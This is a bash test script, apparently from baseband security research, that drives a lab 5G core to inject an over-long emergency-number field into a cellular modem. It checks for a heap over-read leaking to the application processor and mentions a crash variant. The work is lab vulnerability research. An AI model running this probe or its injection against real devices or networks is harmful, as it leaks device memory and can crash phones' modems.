#!/usr/bin/env bash
# 12_leak_probe.sh -- OTA probe for the SILENT half of finding 12.
#
#   FLASH_SCRIPT=<reflash script> ./12_leak_probe.sh <tag> [KEY=VAL ...]
#
# bh_quick.sh scores a run by "did the CP die".  THIS RUN MUST NOT KILL THE CP: the finding
# here is that the modem survives and hands out-of-bounds heap bytes upward.  The verdict is
# therefore inverted and has three parts, all of which must hold:
#
#   1. the whole word was served                 (else the run tested nothing)
#   2. the CP is ALIVE afterwards                (a dead CP means L overshot -> that is the
#                                                 DoS, run 12_regaccept_7a_buffmgr_1035.env)
#   3. the sub-services bytes visible from the   <- THE FINDING
#      AP contain octets that were never sent
#
# The payload fills every supplied sub-services octet with 0xAA (or 0x41 with the printable
# variant), so ANY other octet coming back is leaked heap.  Part 3 failing while 1 and 2 hold
# is a PUBLISHABLE NEGATIVE: it bounds the bug at "internal over-read, does not reach the AP
# on this build".  Report it as such -- do not retry it as if it were a flaky crash.
set -u
TAG="${1:?usage: 12_leak_probe.sh <tag> [KEY=VAL ...]}"; shift
T=/tmp/basescope; OUT="$T/leak_$TAG"; mkdir -p "$OUT"
AT=/mnt/ralph/at.py
say(){ echo "[$(date -u +%H:%M:%S)] $*"; }
atcmd(){ timeout 25 python3 "$AT" "$1" 2>/dev/null; }

# Marker: the filler byte the payload supplies.  Everything else in the field is leaked.
MARKER="${LEAK_MARKER:-aa}"

if ! atcmd 'AT+CPIN?' | grep -q READY; then
    say "=== baseband silent -- reflashing stock ==="
    [ -x "${FLASH_SCRIPT:-}" ] || { echo "set FLASH_SCRIPT=<reflash script>"; exit 4; }
    bash "$FLASH_SCRIPT" 2>&1 | tail -2 | sed 's/^/    /'
    for i in $(seq 1 10); do atcmd 'AT+CPIN?' | grep -q READY && break; sleep 10; done
fi

say "=== slog capture ==="
pkill -f "parse_log[s].py" 2>/dev/null
timeout 30 adb shell 'sh -c ": > /var/volatile/slog.log"' >/dev/null 2>&1
: > "$OUT/slog.txt"; cd /mnt/overwrite-module/c-based || exit 1
setsid bash -c "adb shell tail -F /var/volatile/slog.log | python3 -u parse_logs.py - > '$OUT/slog.txt' 2>&1" & disown
sleep 5

say "=== warm-up: clean attach, no injection ==="
cd /mnt/testbed || exit 1
atcmd 'AT+CFUN=0' >/dev/null
./stop-gnb.sh >/dev/null 2>&1; ./stop-core.sh >/dev/null 2>&1
for i in $(seq 1 20); do pgrep -x qcore >/dev/null || break; sleep 2; done
env -u QCORE_NAS_INJECT -u QCORE_NAS_INJECT_HEXES -u QCORE_NAS_KSI ./start-core.sh >/dev/null 2>&1; sleep 8
./start-gnb.sh >/dev/null 2>&1; sleep 8
atcmd 'AT+CFUN=1' >/dev/null
for i in $(seq 1 8); do sleep 10; R=$(atcmd 'AT+C5GREG?' | grep -o '0,[0-9]*'); [ "$R" = "0,1" ] && break; done
say "    warm-up C5GREG=${R:-none}"
[ "${R:-}" = "0,1" ] || { say "!!! warm-up did not register -- ABORT (would be a false negative)"; exit 3; }

# BASELINE read-back BEFORE the injection, so "the field looks odd" can be told apart from
# whatever the modem normally reports.  Without this a positive is not defensible.
say "=== baseline emergency-number read-back (pre-injection) ==="
for c in 'AT+QECCNUM?' 'AT+QECCNUM=0' 'AT+QECCNUM=1' 'AT^ECCLIST?' 'AT+CNUM' 'AT+SPECC?'; do
    printf '%s => ' "$c" >> "$OUT/at_before.txt"
    atcmd "$c" >> "$OUT/at_before.txt" 2>&1
done
sed 's/^/    /' "$OUT/at_before.txt"

say "=== armed attach ==="
atcmd 'AT+CFUN=0' >/dev/null
./stop-gnb.sh >/dev/null 2>&1; ./stop-core.sh >/dev/null 2>&1
for i in $(seq 1 20); do pgrep -x qcore >/dev/null || break; sleep 2; done
for kv in "$@"; do export "$kv"; done
./start-core.sh >/dev/null 2>&1; sleep 8; ./start-gnb.sh >/dev/null 2>&1; sleep 8
atcmd 'AT+CFUN=1' >/dev/null
ALIVE=1
for i in $(seq 1 8); do
    sleep 15
    A=$(atcmd 'AT+CPIN?' | grep -oE 'READY|ERROR: [0-9]+')
    say "    t=$((i*15))s AT=${A:-<SILENT -- CP asserted>}"
    [ -z "$A" ] && { ALIVE=0; break; }
done
sleep 20

echo
echo "--- (1) slots served ---"
grep -a 'NAS INJECTION SEQ' /mnt/testbed/logs/qcore.log | tail -1

echo "--- (2) CP alive? ---"
if [ "$ALIVE" = "1" ]; then
    echo "    ALIVE -- correct for a leak run"
else
    echo "    DEAD -- you ran the DoS, not the leak."
    grep -aoE "ASSERT[_A-Z]*: File: [^ ]+ Line: [0-9]+" "$OUT/slog.txt" | sort | uniq -c
    echo "    Lower the declared sub-services length below the block boundary"
    echo "    (scripts/12_mkleak_hex.py prints the prediction) and re-run."
fi

echo "--- did the vulnerable path even run? (slog) ---"
grep -aiE "ext_ecc_list|subservice len|regn_stat_ind ext_ecc|PHONE_RecvRegnStatInd" \
     "$OUT/slog.txt" | tail -20 | sed 's/^/    /'
echo "    ^ 'subservice len is [N]' printing the DECLARED length proves the parser accepted"
echo "      an over-long field.  Absent => the path did not run; the run tested nothing."

echo "--- (3) post-injection read-back ---"
for c in 'AT+QECCNUM?' 'AT+QECCNUM=0' 'AT+QECCNUM=1' 'AT^ECCLIST?' 'AT+CNUM' 'AT+SPECC?'; do
    printf '%s => ' "$c" >> "$OUT/at_after.txt"
    atcmd "$c" >> "$OUT/at_after.txt" 2>&1
done
sed 's/^/    /' "$OUT/at_after.txt"

echo "--- diff vs baseline ---"
diff -u "$OUT/at_before.txt" "$OUT/at_after.txt" | sed 's/^/    /' || true

echo
echo "=== VERDICT ==="
echo "  LEAK CONFIRMED only if: word fully served AND CP alive AND the read-back shows"
echo "  octets that are not 0x${MARKER} (and not present in the baseline)."
echo "  Evidence: $OUT/{slog.txt,at_before.txt,at_after.txt}"
say "DUT: CPIN=$(atcmd 'AT+CPIN?' | grep -oE 'READY|ERROR: [0-9]+' || echo '<silent>')"
